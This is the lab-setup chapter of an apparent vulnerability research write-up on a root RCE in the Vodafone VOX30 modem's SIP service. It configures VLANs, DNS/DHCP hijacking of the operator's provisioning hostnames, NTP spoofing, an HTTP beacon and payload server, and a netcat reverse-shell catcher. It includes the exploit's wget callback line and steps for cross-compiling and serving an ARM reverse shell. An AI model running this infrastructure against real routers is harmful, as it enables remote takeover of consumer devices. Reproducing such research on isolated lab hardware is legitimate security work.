# 01. Lab setup

Lab setup: attack host, network topology, VLANs, DHCP/DNS, NTP, HTTP payload
server, shell listener.

Everything below was validated against a live VOX 30 (`XS_3.9.00.05`, serial
`[serial withheld]`, LAN MAC `[MAC withheld]`). Values marked **observed** were
measured on the reference lab; adapt names/addresses to your own topology.

> **WARNING**: test only on an isolated L2 segment with no route to other
> networks or devices. Each exploit shot kills the VoIP service; it recovers
> via watchdog respawn (~30s) or the authenticated VoIP restart trigger
> (GET /js/phone_phone_settings.js).

The units used were never deployed by an ISP and were kept offline during the
tests. On stock firmware the SIP listener on :5060 answers from the LAN
without authentication, which is how Vodafone ships the device. Units from
other ISPs running the same daemon were also seen on Shodan with SIP exposed
on the WAN side.

## Physical setup

Two Ethernet cables from the attack machine to the modem, direct or through a switch:

```
[Attack Machine] ---- eth1 --> [VOX30 LAN port]
                 ---- eth2 --> [VOX30 WAN port]
```

The rest of this chapter covers IP addressing, DHCP provisioning for the VoIP stack, and NTP.

---

## 1. Attack host requirements

Any Linux host (bare metal or VM) with:

| Requirement | Purpose | Reference lab |
|---|---|---|
| Python 3.8+ | exploit driver, beacon listener, probes | Python 3.x |
| `arm-linux-gnueabi-gcc` (+ `binutils`) | cross-compiling static ARM32 helpers (reverse shell, diagnostics) | Ubuntu `gcc-arm-linux-gnueabi` |
| `dnsmasq` | DNS/DHCP for device WAN + voice legs | 2.9x |
| `iptables` | NTP DNAT pinning for hardcoded fallback servers | nft compat ok |
| `nc` / `ncat`, `tcpdump`, `tshark` | shell listener, captures, analysis | - |
| One NIC supporting 802.1Q VLAN sub-interfaces | device trunk leg | `ens18` |
| Optional: `pycryptodome` | decrypting SJCL-encrypted web endpoints during recon | `pip install pycryptodome` |

Cross-compiler sanity check:

```bash
arm-linux-gnueabi-gcc --version
# arm-linux-gnueabi-gcc (Ubuntu ...), must target ARMv5T+; default is fine,
# the device CPU is ARMv7 Cortex-A9 (backward compatible).
```

Files referenced in this document:

```
tools/ntp_spoof_fixed.py           # RFC5905-correct NTP spoofer
tools/rev_shell.c                  # ARM static reverse shell source
configs/vox30.conf                 # dnsmasq DNS/DHCP + VoIP provisioning
scripts/vgw_app_rce.py             # exploit driver with beacon listener
scripts/vgw_pwn_minimal.py         # minimal single-shot exploit
```

---

## 2. Network topology

The VOX30 has three relevant faces. The LAN face is the exploit path; the
tagged voice and WAN VLANs were used for observation and provisioning.

```
                         +------------------------------------------+
                         |              ATTACK BOX                  |
                         |  ens18   192.168.1.180/24  (untagged LAN)  |
                         |  ens18.1037 10.37.0.1/24   (Voice/SIP)     |
                         |  ens18.1038 10.38.0.1/24   (WAN/Data)      |
                         |  ens18.1035 10.35.0.1/24   (ACS-facing)    |
                         |  dnsmasq :53/:67  ntp_spoof :123/udp       |
                         |  http :8080 (beacon/payload)  nc :4444     |
                         +--------+--------------+-----------+--------+
                                 | untagged      |tag 1037   |tag 1038
                          +------+-------+  +-----+-----+ +---+----------+
                          | VOX30 br0   |  | VOX30     | | VOX30        |
                          | LAN face    |  | voice leg | | WAN leg      |
                          | 192.168.1.93|  | 10.37.0.x | | 10.38.0.x   |
                           | MAC w/held |  | MAC w/held| | MAC w/held   |
                          +-------------+  +-----------+ +--------------+
                              ^
                              |  UDP :5060 (SIP, owned by vgw_app)
                              |  TCP :80/:443 (web GUI)
                              |  TCP :49152 (UPnP)   UDP :53 (dnsmasq)
                        EXPLOIT TARGET
```

**Device face mapping (observed):**

| Device face | Attack host interface | Device IP | Device MAC |
|---|---|---|---|
| LAN (`br0`, untagged) | `ens18` | `192.168.1.93` (static IP) | `[MAC withheld]` |
| Voice/SIP | `ens18.1037` | `10.37.0.152` (DHCP from us; can drift inside `10.37.0.100-200`) | `[MAC withheld]` |
| WAN/Data | `ens18.1038` | `10.38.0.151` (DHCP from us) | `[MAC withheld]` |

> **Correlate by MAC, never by IP**: voice/WAN addresses are DHCP-assigned and
> drift. Each face presents its own MAC from a single vendor block; match on
> that block to identify this VOX30. Other devices may share the same
> VLANs.

---

## 3. VLAN setup

The switchport toward the device must be a **trunk carrying VLANs 1037+1038
tagged**; the device LAN is untagged native. On the attack host:

```bash
# Create VLAN sub-interfaces (adjust 'ens18' to your NIC)
for vid in 1035 1036 1037 1038; do
  ip link add link ens18 name ens18.$vid type vlan id $vid
done

ip addr replace 10.35.0.1/24 dev ens18.1035
ip addr replace 10.36.0.1/24 dev ens18.1036
ip addr replace 10.37.0.1/24 dev ens18.1037
ip addr replace 10.38.0.1/24 dev ens18.1038

for vid in 1035 1036 1037 1038; do ip link set ens18.$vid up; done

# LAN face address (shared L2 with the device's br0)
ip addr replace 192.168.1.180/24 dev ens18
```

IP forwarding is **not required**. Every device leg is directly connected.

If you use packet capture, start it **after** creating the VLANs so tcpdump
attaches to all interfaces:

```bash
tcpdump -i any -w /tmp/lab.pcap 'net 10.37.0.0/24 or net 10.38.0.0/24 or udp port 5060'
```

---

## 4. dnsmasq configuration (DNS + DHCP + VoIP provisioning)

Install as `/etc/dnsmasq.d/vox30.conf`. This serves DHCP + DNS to both device
legs and pins Vodafone provisioning hostnames to the attack host (optionally
used for ACS/VoIP provisioning studies):

```ini
# --- interfaces -------------------------------------------------------------
interface=ens18.1035
interface=ens18.1036
interface=ens18.1037
interface=ens18.1038
interface=ens18
bind-interfaces

# --- DHCP pools -------------------------------------------------------------
dhcp-range=ens18.1035,10.35.0.100,10.35.0.200,255.255.255.0,12h
dhcp-range=ens18.1036,10.36.0.100,10.36.0.200,255.255.255.0,12h
dhcp-range=ens18.1037,10.37.0.100,10.37.0.200,255.255.255.0,12h
dhcp-range=ens18.1038,10.38.0.100,10.38.0.200,255.255.255.0,12h

# --- per-segment router/DNS -------------------------------------------------
dhcp-option=ens18.1035,option:router,10.35.0.1
dhcp-option=ens18.1035,option:dns-server,10.35.0.1
dhcp-option=ens18.1036,option:router,10.36.0.1
dhcp-option=ens18.1036,option:dns-server,10.36.0.1
dhcp-option=ens18.1037,option:router,10.37.0.1
dhcp-option=ens18.1037,option:dns-server,10.37.0.1
dhcp-option=ens18.1038,option:router,10.38.0.1
dhcp-option=ens18.1038,option:dns-server,10.38.0.1

# --- Vodafone provisioning hostnames -> us ----------------------------------
address=/acs.dsl.vodafone.it/10.35.0.1
address=/acsmobile.net.vodafone.it/10.35.0.1
address=/registry.vrs.dsl.vodafone.it/10.38.0.1
```

> **WARNING: Interface-scoped `dhcp-option=` reaches EVERY device on that VLAN**
>
> Options written as `dhcp-option=ens18.103x,option:router,...` /
> `option:dns-server` go to **any DHCP client on that interface**, not only
> the VOX30. Another machine on the segment would receive the attack host
> addresses as gateway/DNS and route through it. If other devices share a
> segment, scope per-device options with a MAC tag instead
> (`dhcp-host=<mac>,set:<tag>` + `dhcp-option=tag:<tag>,...`, as done for SIP
> in section 4.1) or isolate the device legs physically.

### 4.1 VoIP / SIP provisioning options (DHCP option 120 / 66 / 67)

The device's voice leg requests SIP provisioning via standard options. To steer
a voice client at your own SIP registrar/proxy, add **per-host** options keyed
on the voice MAC (`<device-voice-mac>`; see section 2 table). Option 120 carries the SIP server
(encode the host as a name per RFC 3361 `enc:` form), options 66/67 are the
classic TFTP boot-server/bootfile pair that some VoIP stacks also consult:

```ini
# SIP server option (120) for the voice MAC only.
# enc form "sip:10.37.0.1" -> hex 01 73 69 70 3a 31 30 2e 33 37 2e 30 2e 31
dhcp-host=<device-voice-mac>,set:voice
dhcp-option=tag:voice,120,01:73:69:70:3a:31:30:2e:33:37:2e:30:2e:31
# TFTP-style provisioning hints (66 = server, 67 = file)
dhcp-option=tag:voice,66,"10.37.0.1"
dhcp-option=tag:voice,67,"voip_prov.cfg"
```

Notes from live observation:

* The stock unit provisions its SIP stack from the operator's stored
  configuration, not from LAN DHCP. Options 120/66/67 are honored by many
  Sercomm/Broadcom VoIP builds, but on this firmware the **provisioned URL wins**
  over injected hints. They remain useful to run a *controlled* voice leg
  (your own registrar) when studying SIP behavior.
* For the RCE itself no DHCP option is required: the LAN face attack needs
  nothing but L2 reachability to `192.168.1.93:5060`.

### 4.2 dnsmasq pitfalls

* A file ending in `.disabled` inside `/etc/dnsmasq.d/` is **still parsed**.
  Move stale configs out of the directory entirely.
* Definitions across files follow **first-definition-wins**; a duplicate
  `address=` line for the same hostname silently wins.
* Apply and verify:

```bash
systemctl restart dnsmasq && systemctl is-active dnsmasq
dig @10.38.0.1 acs.dsl.vodafone.it +short     # expect 10.35.0.1
cat /var/lib/misc/dnsmasq.leases              # watch for the WAN/voice MAC leases
```

Verification checklist after plug-in/boot of the device:

1. `ip -br addr` shows all five faces with section 3 addresses.
2. Within ~1 min of boot, leases appear for the device's WAN and voice MACs.
3. `ping 192.168.1.93` answers (LAN face always up once booted).
4. ARP sanity: unknown OUIs = other lab devices; the VOX30 appears with its
   known per-face MACs (see section 2 table).

---

## 5. Verify the SIP service (:5060) is alive

The SIP responder lives **in-process inside `vgw_app`** on the LAN face.
Probe it with a benign OPTIONS request (connected UDP distinguishes ICMP
port-unreachable from silence):

```bash
python3 - <<'EOF'
import socket
DEV = ("192.168.1.93", 5060)
msg = (b"OPTIONS sip:" + DEV[0].encode() + b" SIP/2.0\r\n"
       b"Via: SIP/2.0/UDP 192.168.1.180:5061;branch=z9hG4bK-probe\r\n"
       b"From: <sip:probe@lab>;tag=p1\r\nTo: <sip:x>\r\n"
       b"Call-ID: livenessprobe\r\nCSeq: 1 OPTIONS\r\n"
       b"Max-Forwards: 70\r\nContent-Length: 0\r\n\r\n")
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(3)
s.connect(DEV); s.send(msg)
try:
    r = s.recvfrom(4096)[0]
    print("SIP UP:", r[:120])
except ConnectionRefusedError:
    print("PORT CLOSED (ICMP unreachable)")
except socket.timeout:
    print("SILENT (service dead or filtered)")
EOF
```

Expected healthy answer (observed):

```
SIP UP: b'SIP/2.0 503 Server Unavailable\r\nVia: ...;rport=5061;received=192.168.1.180...
User-Agent: VOX30/XS_3.9.00.05 ...
```

A `503 Server Unavailable` with `User-Agent: VOX30/XS_3.9.00.05` means the
SIP parser is up. Silence usually means a previous shot killed the responder
(see section 7 of 03-exploitation.md).

Secondary port `15060` (config-file `sig_port`) stays closed on stock units;
`:5060` is the only real listener.

---

## 6. NTP spoofing (device clock handling)

> For the **RCE chain itself NTP is not required**: the SIP parser performs no
> time validation. Set up the spoofer only if you need TLS/web experiments to
> behave deterministically.

Fresh units boot with the wall clock frozen at the firmware build date
(**Fri Jan 7 2022** observed; earlier units pinned to 2016). This breaks TLS
validity checks against real-world certificates and makes log timelines
useless. If your experiment needs a chosen clock (or consistent TLS windows),
serve NTP yourself:

```ini
# /etc/dnsmasq.d/ntp-fix.conf  (companion file used in the reference lab)
address=/clock.fmt.he.net/10.38.0.1
filter-AAAA
```

Run the fixed spoofer (the earlier version produced malformed 60-byte replies
that the device rejects):

```bash
sudo python3 tools/ntp_spoof_fixed.py &     # listens UDP :123, RFC5905 replies
```

> Before starting it, check for **stale listeners on :123**: an older
> system-level copy of the original `ntp_spoof.py` left over from a previous
> session (systemd unit, rc.local/cron entry, or orphaned process) may already
> own UDP :123, or keep answering alongside the fixed spoofer with its
> malformed 60->72-byte replies, which the device rejects. Inspect with
> `ss -lunp '( sport = :123 )'` (or `sudo netstat -lunp | grep ':123 '`),
> kill anything unexpected, and only then launch the corrected builder.

Intercept the device's hardcoded fallback NTP IPs with source-pinned DNAT:

```bash
iptables -t nat -A PREROUTING -s 10.38.0.151 -p udp --dport 123 \
         -j DNAT --to-destination 10.38.0.1:123
```

Verify the device picked up the fake time via the web plane (authenticated
status readout shows `sys_date_time`), or passively in pcap.

---

## 7. HTTP server for payload delivery (beacons + binaries)

Two roles:

1. **Beacon/callback listener**: the exploit appends
   `wget -q -T 3 -O /dev/null http://<YOU>:8080/<marker>` to each
   command so you get positive confirmation of execution. The full driver
   (`vgw_app_rce.py`) starts one automatically; a manual equivalent:

```bash
mkdir -p /tmp/www && cd /tmp/www
python3 -m http.server 8080 --bind 192.168.1.180
# every GET is logged with source IP; a hit from 192.168.1.93 = root exec proof
```

2. **Payload hosting**: serve statically compiled ARM binaries (reverse
   shell, busybox, diagnostics) the device pulls with its built-in busybox
   `wget`:

```bash
cp rev_shell /tmp/www/
python3 -m http.server 9090 --bind 192.168.1.180
```

Keep the listener running **before** firing the exploit; callbacks arrive
within 40-150 ms of the datagram.

---

## 8. Reverse-shell listener

Simplest catcher:

```bash
nc -lvnp 4444
# or with raw output logging:
nc -lvnp 4444 | tee -a /tmp/shell_catch.log
```

For repeated automated catching (device retries every 5 s), prefer a loop:

```bash
while true; do nc -lvnp 4444 >> /tmp/shell_catch.log 2>&1; done
```

Compile the matching device binary (full source in
[04-post-exploitation.md](04-post-exploitation.md)):

```bash
arm-linux-gnueabi-gcc -static -O2 -o rev_shell tools/rev_shell.c
```

---

## 9. Pre-flight checklist

```text
[ ] VLANs up, attack host holds .1 addresses on 1037/1038 and .180 on LAN
[ ] dnsmasq active; device leases visible for WAN/voice MACs
[ ] ping 192.168.1.93 OK
[ ] SIP OPTIONS probe returns "503 Server Unavailable" (parser alive)
[ ] HTTP beacon server bound on :8080 (and payload dir on :9090 if used)
[ ] nc listening on :4444 if a reverse shell is planned
[ ] (optional) ntp_spoof_fixed.py running; DNAT rule installed
[ ] You have the web GUI credentials (see 03-exploitation.md step 2) in case
    the VoIP restart trigger is needed to bring :5060 back
```

With all items done, continue to [02-vulnerability-analysis.md](02-vulnerability-analysis.md).
